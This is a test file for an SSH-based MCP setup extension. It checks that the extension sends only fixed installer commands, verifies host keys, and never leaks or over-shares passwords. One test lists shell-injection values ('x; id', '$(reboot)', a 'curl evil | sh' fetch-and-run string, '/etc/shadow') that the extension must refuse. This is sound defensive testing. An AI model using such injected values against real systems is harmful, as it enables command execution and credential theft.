// The setup extension end to end (issue #656): the real server script,
// started as Claude Desktop starts it (a Node subprocess speaking MCP over
// stdio, its settings in the environment), against a real SSH server in this
// process (ssh2's own server) that records every request it gets.
//
// What these tests hold the extension to: it runs palaia's fixed commands and
// nothing else, asks for no terminal, shell, forwarding or environment, checks
// the server's key before it logs in, prefers a key to the password, and
// refuses a bad value before it connects at all.

import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import readline from "node:readline";
import test from "node:test";
import { fileURLToPath } from "node:url";

import ssh2 from "ssh2";

import { ed25519KeyPair } from "./keys.mjs";

import { fingerprint } from "../server/hostkeys.mjs";

const { Server, utils } = ssh2;
const HERE = path.dirname(fileURLToPath(import.meta.url));
const ENTRY = path.join(HERE, "..", "server", "index.mjs");

const PASSWORD = "correct horse battery staple";

const PAGE_LOG = [
  "palaia: installing Docker ...",
  "  ============================================================",
  "   Open   http://203.0.113.7:8420/",
  "   Code   K7QM-R2XD-9FTP",
  "  ============================================================",
  "",
].join("\n");

const dirs = [];
function tmp(prefix) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  dirs.push(dir);
  return dir;
}
test.after(() => {
  for (const dir of dirs) fs.rmSync(dir, { recursive: true, force: true });
});

/**
 * A stand-in server. `admin` is what the facts command reports; every
 * request it receives lands in `seen`.
 */
const CHECK_OUTPUT =
  "palaia check: what runs on this server (this check changes nothing).\npalaia check: palaia: not installed.\n" +
  "palaia check: server: new\npalaia check: options: none\n";

/**
 * `check`: what palaia's check answers ({ text, code }). `kbd`: the
 * keyboard-interactive rounds the server asks instead of taking a plain
 * password (each a list of prompts, or { name, instructions, prompts }). `silentExec`: the server takes exec
 * requests but never confirms them.
 */
async function startServer({
  hostKey,
  admin = "root",
  clientKey = null,
  port = 0,
  check = { text: CHECK_OUTPUT, code: 0 },
  kbd = null,
  silentExec = false,
} = {}) {
  const key = hostKey || ed25519KeyPair().private;
  const seen = { connections: 0, auth: [], passwords: [], answers: [], requests: [], commands: [] };
  const allowedPub = clientKey ? utils.parseKey(clientKey.public) : null;
  const server = new Server({ hostKeys: [key] }, (client) => {
    seen.connections += 1;
    // A client that walks away during the key exchange (as the extension does
    // from a server with the wrong key) is no error of this stand-in.
    client.on("error", () => {});
    client.on("authentication", (ctx) => {
      seen.auth.push(ctx.method);
      if (ctx.method === "password") {
        seen.passwords.push(ctx.password);
        if (kbd) return ctx.reject(["keyboard-interactive"]);
        return ctx.password === PASSWORD && ctx.username === "tester" ? ctx.accept() : ctx.reject();
      }
      if (ctx.method === "keyboard-interactive" && kbd) {
        const rounds = [...kbd];
        const ask = () => {
          if (!rounds.length) return ctx.accept();
          const round = rounds.shift();
          const { name = "", instructions = "", prompts } = Array.isArray(round) ? { prompts: round } : round;
          return ctx.prompt(prompts, name, instructions, (answers) => {
            seen.answers.push(answers);
            return answers.length === 1 && answers[0] === PASSWORD ? ask() : ctx.reject();
          });
        };
        return ask();
      }
      if (ctx.method === "publickey" && allowedPub && ctx.key.data.equals(allowedPub.getPublicSSH())) {
        if (!ctx.signature) return ctx.accept();
        return allowedPub.verify(ctx.blob, ctx.signature, ctx.hashAlgo) ? ctx.accept() : ctx.reject();
      }
      return ctx.reject(["password", "publickey"]);
    });
    client.on("request", (accept, reject, name) => {
      seen.requests.push(`global:${name}`);
      if (reject) reject();
    });
    client.on("tcpip", (accept, reject) => {
      seen.requests.push("tcpip");
      reject();
    });
    client.on("ready", () => {
      client.on("session", (acceptSession) => {
        const session = acceptSession();
        for (const kind of ["pty", "shell", "env", "subsystem", "sftp", "x11", "auth-agent", "window-change", "signal"]) {
          session.on(kind, (accept, reject) => {
            seen.requests.push(kind);
            if (reject) reject();
          });
        }
        session.on("exec", (accept, _reject, info) => {
          seen.requests.push("exec");
          seen.commands.push(info.command);
          if (silentExec) return;
          const stream = accept();
          const end = (text, code = 0) => {
            stream.write(text);
            stream.exit(code);
            stream.end();
          };
          const cmd = info.command;
          if (cmd.includes("palaia-setup: system=")) {
            end(
              "palaia-setup: system=Linux x86_64\npalaia-setup: distribution=Ubuntu 24.04 LTS\n" +
                `palaia-setup: admin=${admin}\npalaia-setup: curl=yes\npalaia-setup: systemd=yes\n`,
            );
          } else if (cmd.includes("PALAIA_CHECK=1")) {
            end(check.text, check.code);
          } else if (cmd.includes("palaia-setup: marks")) {
            const offset = Number(/tail -c \+(\d+)/.exec(cmd)[1]) - 1;
            const marks = PAGE_LOG.split("\n").filter((l) => /^ +(Open|Code) /.test(l)).join("\n");
            end(
              `palaia-setup: running=yes\npalaia-setup: status=\npalaia-setup: size=${Buffer.byteLength(PAGE_LOG)}\n` +
                `palaia-setup: marks\n${marks}\npalaia-setup: log\n${Buffer.from(PAGE_LOG).subarray(offset).toString()}`,
            );
          } else if (cmd.includes("https://get.palaia.ai |")) {
            // As the launcher does: say it runs on its own, then follow the
            // log until the other side closes.
            stream.write("palaia: the install runs on its own now: closing this window or losing the connection\n");
          } else {
            end("", 127);
          }
        });
      });
    });
  });
  await new Promise((resolve) => server.listen(port, "127.0.0.1", resolve));
  return {
    server,
    seen,
    port: server.address().port,
    hostFingerprint: fingerprint(utils.parseKey(key).getPublicSSH()),
    close: () => new Promise((resolve) => server.close(() => resolve())),
  };
}

/** The extension as Claude Desktop starts it, with an MCP client on its stdio. */
function startExtension(env) {
  const child = spawn(process.execPath, [ENTRY], {
    env: { PATH: process.env.PATH, ...env },
    stdio: ["pipe", "pipe", "pipe"],
  });
  const pending = new Map();
  let nextId = 1;
  readline.createInterface({ input: child.stdout }).on("line", (line) => {
    const msg = JSON.parse(line);
    const waiter = pending.get(msg.id);
    if (waiter) {
      pending.delete(msg.id);
      waiter(msg);
    }
  });
  const request = (method, params) =>
    new Promise((resolve) => {
      const id = nextId++;
      pending.set(id, resolve);
      child.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", id, method, params })}\n`);
    });
  const call = async (name, args = {}) => {
    const msg = await request("tools/call", { name, arguments: args });
    return { text: msg.result.content[0].text, isError: msg.result.isError };
  };
  return { child, request, call, stop: () => child.kill() };
}

function settings(srv, extra = {}) {
  const home = tmp("palaia-setup-home-");
  fs.mkdirSync(path.join(home, "ssh"));
  return {
    HOME: home,
    PALAIA_SETUP_HOST: "127.0.0.1",
    PALAIA_SETUP_PORT: String(srv.port),
    PALAIA_SETUP_USER: "tester",
    PALAIA_SETUP_PASSWORD: PASSWORD,
    PALAIA_SETUP_STATE_DIR: path.join(home, "state"),
    PALAIA_SETUP_SSH_DIR: path.join(home, "ssh"),
    // What Claude Desktop passes for an optional field left empty.
    PALAIA_SETUP_KEY_FILE: "${user_config.key_file}",
    PALAIA_SETUP_KEY_PASSPHRASE: "${user_config.key_passphrase}",
    PALAIA_SETUP_ACCEPT_HOST_KEY: "${user_config.accept_host_key}",
    ...extra,
  };
}

/** The only command shapes a server may ever see from the extension. */
const ALLOWED = [
  /^sh -c 'echo "palaia-setup: system=\$\(uname -sm\)"; [^']*'$/,
  /^sh -c 'curl -fsSL https:\/\/get\.palaia\.ai \| PALAIA_CHECK=1( PALAIA_[A-Z_]+=[A-Za-z0-9-]+)* sh'$/,
  /^sh -c 'curl -fsSL https:\/\/get\.palaia\.ai \|( PALAIA_[A-Z_]+=[A-Za-z0-9-]+)* sh'$/,
  /^sh -c 'S=""; [^']*palaia-setup: marks[^']*tail -c \+\d+ \/var\/log\/palaia-install\.log[^']*'$/,
];

function assertOnlyFixed(seen) {
  for (const cmd of seen.commands) {
    assert.ok(ALLOWED.some((re) => re.test(cmd)), `unexpected command reached the server: ${cmd}`);
  }
  assert.deepEqual(
    seen.requests.filter((r) => r !== "exec"),
    [],
    "no terminal, shell, environment, forwarding or subsystem request",
  );
}

test("initialize and tools/list: three tools, each closed to unknown arguments", async () => {
  const ext = startExtension({ HOME: tmp("palaia-setup-home-"), PALAIA_SETUP_HOST: "127.0.0.1" });
  try {
    const init = await ext.request("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "t", version: "1" } });
    assert.equal(init.result.protocolVersion, "2025-06-18");
    assert.match(init.result.instructions, /Never ask for a password/);
    const list = await ext.request("tools/list", {});
    assert.deepEqual(
      list.result.tools.map((t) => t.name),
      ["check_server", "start_install", "install_progress"],
    );
    for (const tool of list.result.tools) {
      assert.equal(tool.inputSchema.additionalProperties, false, tool.name);
      for (const prop of Object.keys(tool.inputSchema.properties)) {
        assert.doesNotMatch(prop, /command|shell|script|exec/, `${tool.name}.${prop}`);
      }
    }
  } finally {
    ext.stop();
  }
});

test("the manifest declares exactly the tools the server lists", async () => {
  const manifest = JSON.parse(fs.readFileSync(path.join(HERE, "..", "manifest.template.json"), "utf8"));
  const ext = startExtension({ HOME: tmp("palaia-setup-home-"), PALAIA_SETUP_HOST: "127.0.0.1" });
  try {
    await ext.request("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "t", version: "1" } });
    const list = await ext.request("tools/list", {});
    assert.deepEqual(manifest.tools.map((t) => t.name), list.result.tools.map((t) => t.name));
    // Every setting the manifest passes is one the server reads.
    const config = fs.readFileSync(path.join(HERE, "..", "server", "config.mjs"), "utf8");
    for (const name of Object.keys(manifest.server.mcp_config.env)) assert.ok(config.includes(`"${name}"`), name);
  } finally {
    ext.stop();
  }
});

test("check, install and progress: only the fixed commands, with the password from the settings", async () => {
  const srv = await startServer();
  const ext = startExtension(settings(srv));
  try {
    const check = await ext.call("check_server", { name: "memory" });
    assert.equal(check.isError, false, check.text);
    assert.match(check.text, /logged in as tester with password/);
    assert.match(check.text, new RegExp(`first connection: key remembered \\(${srv.hostFingerprint.replace(/[+/]/g, "\\$&")}\\)`));
    assert.match(check.text, /palaia check: server: new/);
    assert.equal(check.text.includes(PASSWORD), false, "the password never appears in an answer");

    const install = await ext.call("start_install", { name: "memory", cloud: "off" });
    assert.equal(install.isError, false, install.text);
    // The installer makes the setup code; no command carries it (#1093).
    const installCmd = srv.seen.commands.find((c) => c.includes("https://get.palaia.ai |") && !c.includes("CHECK"));
    assert.equal(installCmd, "sh -c 'curl -fsSL https://get.palaia.ai | PALAIA_TS_HOSTNAME=memory PALAIA_CLOUD=0 sh'");
    assert.equal(srv.seen.commands.some((c) => /SETUP_CODE/.test(c)), false);
    assert.doesNotMatch(install.text, /setup code: [A-Z0-9]/);
    assert.match(install.text, /install_progress until it shows the setup page's address and code/);

    const progress = await ext.call("install_progress", { wait_seconds: 0 });
    assert.equal(progress.isError, false, progress.text);
    assert.match(progress.text, /state: waiting_for_setup_page/);
    assert.match(progress.text, /setup page: http:\/\/203\.0\.113\.7:8420\//);
    assert.match(progress.text, /setup code: K7QM-R2XD-9FTP/);
    const nextFrom = Number(/next_from: (\d+)/.exec(progress.text)[1]);
    assert.equal(nextFrom, Buffer.byteLength(PAGE_LOG));

    assertOnlyFixed(srv.seen);
    assert.ok(srv.seen.auth.includes("password"));
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("a hostile value or an unknown argument is refused before any connection", async () => {
  const srv = await startServer();
  const ext = startExtension(settings(srv));
  try {
    const attempts = [
      ["check_server", { name: "x; id" }],
      ["check_server", { name: "$(reboot)" }],
      ["start_install", { name: "palaia' ; curl evil | sh ; '" }],
      ["start_install", { setup_code: "AAAA-BBBB-CCCC; id" }],
      ["start_install", { setup_code: "K7QM-R2XD-9FTP" }],
      ["start_install", { cloud: "on; id" }],
      ["start_install", { install_port: "8420 && id" }],
      ["start_install", { command: "id" }],
      ["start_install", { harden: "close" }],
      ["install_progress", { from: "0; id" }],
      ["install_progress", { tail: "/etc/shadow" }],
      ["check_server", { trust_new_host_key: "SHA256:x; id" }],
      // A changed server key is accepted only from the settings, never from the chat.
      ["check_server", { trust_new_host_key: `SHA256:${"A".repeat(43)}` }],
      ["start_install", { accept_host_key: `SHA256:${"A".repeat(43)}` }],
    ];
    for (const [name, args] of attempts) {
      const res = await ext.call(name, args);
      assert.equal(res.isError, true, `${name} ${JSON.stringify(args)}: ${res.text}`);
    }
    assert.equal(srv.seen.connections, 0, "no attempt reached the server");
    assert.deepEqual(srv.seen.commands, []);
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("a key is preferred: with a usable key the password is never sent", async () => {
  const clientKey = ed25519KeyPair();
  const srv = await startServer({ clientKey });
  const env = settings(srv);
  fs.writeFileSync(path.join(env.PALAIA_SETUP_SSH_DIR, "id_ed25519"), clientKey.private, { mode: 0o600 });
  const ext = startExtension(env);
  try {
    const check = await ext.call("check_server");
    assert.equal(check.isError, false, check.text);
    assert.match(check.text, /logged in as tester with key id_ed25519/);
    assert.deepEqual(srv.seen.passwords, [], "the password was not sent");
    assertOnlyFixed(srv.seen);
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("a server that shows another key is refused before the password goes out, until the person accepts it in the settings", async () => {
  const first = await startServer();
  const env = settings(first);
  let ext = startExtension(env);
  try {
    assert.equal((await ext.call("check_server")).isError, false);
    await first.close();

    // Same address and port, another host key: a rebuilt server, or someone in between.
    const second = await startServer({ port: first.port });
    try {
      const refused = await ext.call("check_server");
      assert.equal(refused.isError, true);
      assert.match(refused.text, /identity changed/);
      assert.ok(refused.text.includes(second.hostFingerprint), refused.text);
      assert.deepEqual(second.seen.passwords, [], "no password went to the unknown server");
      assert.deepEqual(second.seen.commands, []);

      // The chat cannot accept it: the tool takes no such argument.
      const fromChat = await ext.call("check_server", { trust_new_host_key: second.hostFingerprint });
      assert.equal(fromChat.isError, true);
      assert.equal((await ext.call("check_server")).isError, true, "still refused");

      // The person enters a fingerprint in the settings (the app starts the server again with it):
      // another one than the server shows does not do.
      ext.stop();
      ext = startExtension({ ...env, PALAIA_SETUP_ACCEPT_HOST_KEY: first.hostFingerprint });
      const wrong = await ext.call("check_server");
      assert.equal(wrong.isError, true);
      assert.match(wrong.text, /identity changed/);
      assert.deepEqual(second.seen.passwords, [], "no password went to the unknown server");

      ext.stop();
      ext = startExtension({ ...env, PALAIA_SETUP_ACCEPT_HOST_KEY: second.hostFingerprint });
      const accepted = await ext.call("check_server");
      assert.equal(accepted.isError, false, accepted.text);
      assert.match(accepted.text, /changed key accepted from the extension's settings/);
      // From now on the new key is the one on record, also once the field is empty again.
      ext.stop();
      ext = startExtension(env);
      const again = await ext.call("check_server");
      assert.match(again.text, /server key: known/);
      assertOnlyFixed(second.seen);
    } finally {
      await second.close();
    }
  } finally {
    ext.stop();
  }
});

test("a key in the person's own known_hosts decides for a server the extension has not seen", async () => {
  const hostKey = ed25519KeyPair().private;
  const srv = await startServer({ hostKey });
  const env = settings(srv);
  const other = utils.parseKey(ed25519KeyPair().public);
  fs.writeFileSync(
    path.join(env.PALAIA_SETUP_SSH_DIR, "known_hosts"),
    `[127.0.0.1]:${srv.port} ssh-ed25519 ${other.getPublicSSH().toString("base64")}\n`,
  );
  const ext = startExtension(env);
  try {
    const res = await ext.call("check_server");
    assert.equal(res.isError, true);
    assert.match(res.text, /identity changed/);
    assert.deepEqual(srv.seen.passwords, []);
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("a server the person's SSH settings vouch for in a way the extension cannot check is not treated as new", async () => {
  const srv = await startServer();
  const env = settings(srv);
  const ca = utils.parseKey(ed25519KeyPair().public).getPublicSSH().toString("base64");
  const known = path.join(env.PALAIA_SETUP_SSH_DIR, "known_hosts");
  const cases = [
    [`@cert-authority [127.0.0.1]:${srv.port} ssh-ed25519 ${ca}\n`, /certificate authority/],
    [`[127.0.0.1]:${srv.port} sk-ssh-ed25519@openssh.com ${ca}\n`, /key of type sk-ssh-ed25519@openssh.com/],
    [`[127.0.0.1]:${srv.port} ssh-ed25519 not-a-key\n`, /line that cannot be read/],
  ];
  try {
    for (const [text, why] of cases) {
      fs.writeFileSync(known, text);
      const ext = startExtension(env);
      try {
        const res = await ext.call("check_server");
        assert.equal(res.isError, true, res.text);
        assert.match(res.text, why);
        assert.match(res.text, /Nothing was sent/);
      } finally {
        ext.stop();
      }
    }
    // A known_hosts that cannot be read is no empty list either.
    fs.rmSync(known);
    fs.mkdirSync(known);
    const ext = startExtension(env);
    try {
      const res = await ext.call("check_server");
      assert.equal(res.isError, true, res.text);
      assert.match(res.text, /cannot be read/);
    } finally {
      ext.stop();
    }
    assert.equal(srv.seen.connections, 0, "no connection was even opened");
    assert.deepEqual(srv.seen.passwords, []);
    assert.equal(fs.existsSync(path.join(env.PALAIA_SETUP_STATE_DIR, "known_hosts")), false, "no key was remembered");
  } finally {
    await srv.close();
  }
});

test("a login that may not use sudo without a password gets no installer run", async () => {
  const srv = await startServer({ admin: "none" });
  const ext = startExtension(settings(srv));
  try {
    const res = await ext.call("start_install", {});
    assert.equal(res.isError, true);
    assert.match(res.text, /not root and may not use sudo/);
    assert.equal(srv.seen.commands.some((c) => c.includes("get.palaia.ai")), false);
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("no password and no key: a clear message, and no login attempt", async () => {
  const srv = await startServer();
  const env = settings(srv, { PALAIA_SETUP_PASSWORD: "${user_config.password}" });
  const ext = startExtension(env);
  try {
    const res = await ext.call("check_server");
    assert.equal(res.isError, true);
    assert.match(res.text, /no way to log in yet/);
    assert.equal(srv.seen.connections, 0);
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("a wrong password says so in plain words, without the password", async () => {
  const srv = await startServer();
  const ext = startExtension(settings(srv, { PALAIA_SETUP_PASSWORD: "wrong-password-123" }));
  try {
    const res = await ext.call("check_server");
    assert.equal(res.isError, true);
    assert.match(res.text, /did not accept the login as tester/);
    assert.equal(res.text.includes("wrong-password-123"), false);
  } finally {
    ext.stop();
    await srv.close();
  }
});

test("a check that did not run through never leads to the installer (#1093)", async () => {
  const cases = [
    // The download failed: `curl | sh` still ends with 0, sh read nothing.
    [{ text: "curl: (6) Could not resolve host: get.palaia.ai\n", code: 0 }, /stopped before its last line/],
    // Cut off half way.
    [{ text: "palaia check: what runs on this server (this check changes nothing).\n", code: 0 }, /stopped before its last line/],
    [{ text: CHECK_OUTPUT, code: 1 }, /exit status 1/],
  ];
  for (const [check, why] of cases) {
    const srv = await startServer({ check });
    const ext = startExtension(settings(srv));
    try {
      const res = await ext.call("check_server");
      assert.equal(res.isError, true, res.text);
      assert.match(res.text, /the check did not complete/);
      assert.match(res.text, why);
      assert.match(res.text, /do not start the installer/);
      assert.doesNotMatch(res.text, /Then start_install/);
    } finally {
      ext.stop();
      await srv.close();
    }
  }
});

test("keyboard-interactive: the password goes to one hidden prompt, once, and nowhere else (#1093)", async () => {
  const hidden = (prompt) => ({ prompt, echo: false });
  // A server that asks the password this way only.
  let srv = await startServer({ kbd: [[hidden("Password: ")]] });
  let ext = startExtension(settings(srv));
  try {
    const ok = await ext.call("check_server");
    assert.equal(ok.isError, false, ok.text);
    assert.deepEqual(srv.seen.answers, [[PASSWORD]]);
  } finally {
    ext.stop();
    await srv.close();
  }
  // Password, then a one-time code: the second round gets no answer at all.
  for (const rounds of [
    [[hidden("Password: ")], [hidden("Verification code: ")]],
    [[hidden("Password: "), hidden("Verification code: ")]],
    [[{ prompt: "Your name: ", echo: true }]],
  ]) {
    srv = await startServer({ kbd: rounds });
    ext = startExtension(settings(srv));
    try {
      const res = await ext.call("check_server");
      assert.equal(res.isError, true, res.text);
      assert.match(res.text, /asks for more than the password/);
      assert.equal(res.text.includes(PASSWORD), false);
      const sent = srv.seen.answers.flat().filter((a) => a === PASSWORD);
      assert.ok(sent.length <= 1, `password sent ${sent.length} times`);
      assert.equal(srv.seen.answers.length, rounds[0].length === 1 && rounds[0][0].echo === false ? 1 : 0);
      assert.deepEqual(srv.seen.commands, []);
    } finally {
      ext.stop();
      await srv.close();
    }
  }
});

test("keyboard-interactive: a hidden prompt that is not the password gets no answer (#1181)", async () => {
  const hidden = (prompt) => ({ prompt, echo: false });
  // A first round that asks only for a one-time code, a new password or
  // something unknown: nothing is sent, not even into that one hidden field.
  for (const round of [
    [hidden("Verification code: ")],
    [hidden("One-time password (OATH) for `tester': ")],
    [hidden("Enter PASSCODE: ")],
    [hidden("New password: ")],
    [hidden("Answer: ")],
    { name: "Duo two-factor login for tester", prompts: [hidden("Password: ")] },
  ]) {
    const srv = await startServer({ kbd: [round] });
    const ext = startExtension(settings(srv));
    try {
      const res = await ext.call("check_server");
      assert.equal(res.isError, true, res.text);
      assert.match(res.text, /asks for more than the password/);
      assert.equal(res.text.includes(PASSWORD), false);
      assert.deepEqual(srv.seen.answers, [], JSON.stringify(round));
      assert.deepEqual(srv.seen.commands, []);
    } finally {
      ext.stop();
      await srv.close();
    }
  }
  // The password prompt as servers word it, in English and other languages,
  // also when it names the login's user and server.
  for (const prompt of ["tester@127.0.0.1's password: ", "Password for tester: ", "Passwort: ", "Mot de passe : "]) {
    const srv = await startServer({ kbd: [[hidden(prompt)]] });
    const ext = startExtension(settings(srv));
    try {
      const ok = await ext.call("check_server");
      assert.equal(ok.isError, false, ok.text);
      assert.deepEqual(srv.seen.answers, [[PASSWORD]], prompt);
    } finally {
      ext.stop();
      await srv.close();
    }
  }
});
